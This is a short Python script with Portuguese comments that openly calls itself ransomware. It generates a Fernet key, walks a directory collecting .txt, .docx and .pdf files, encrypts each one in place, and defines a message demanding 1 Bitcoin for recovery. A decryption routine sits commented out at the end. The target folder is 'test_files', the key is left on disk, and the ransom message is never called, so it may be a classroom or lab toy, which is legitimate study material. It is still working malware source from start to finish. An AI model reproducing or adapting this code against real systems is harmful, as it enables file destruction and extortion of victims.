from cryptography.fernet import Fernet
import os

#1 Gerar uma chave de criptografia
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)


#2 Carregar a chave de criptografia
def load_key():
    return open("secret.key", "rb").read()

#3 Criptografar os arquivos
def encrypt_file(file_path, key):
    f = Fernet(key)
    with open(file_path, "rb") as file:
        file_data = file.read()
    encrypted_data = f.encrypt(file_data)
    with open(file_path, "wb") as file:
        file.write(encrypted_data)

#4 Encontrar os arquivos a serem criptografados

def find_files_to_encrypt(directory):
    files_to_encrypt = []
    for root, dirs, files in os.walk(directory):
        for file in files:
            if file.endswith((".txt", ".docx", ".pdf")):  # Adicione as extensões de arquivo que deseja criptografar
                files_to_encrypt.append(os.path.join(root, file))
    return files_to_encrypt

#5 Mensagem de resgate
def display_ransom_message():
    print("Seus arquivos foram criptografados! Para recuperá-los, envie 1 Bitcoin para o endereço XYZ e entre em contato conosco.")

#6 execução do ransomware
def main():
    generate_key()
    key = load_key()
    directory_to_encrypt = find_files_to_encrypt("test_files")
    for file_path in directory_to_encrypt:
        encrypt_file(file_path, key)

if __name__ == "__main__":
    main()

# #6 Descriptografar os arquivos
# def decrypt_file(file_path, key):
#     f = Fernet(key)
#     with open(file_path, "rb") as file:
#         encrypted_data = file.read()
#     decrypted_data = f.decrypt(encrypted_data)
#     with open(file_path, "wb") as file:
#         file.write(decrypted_data)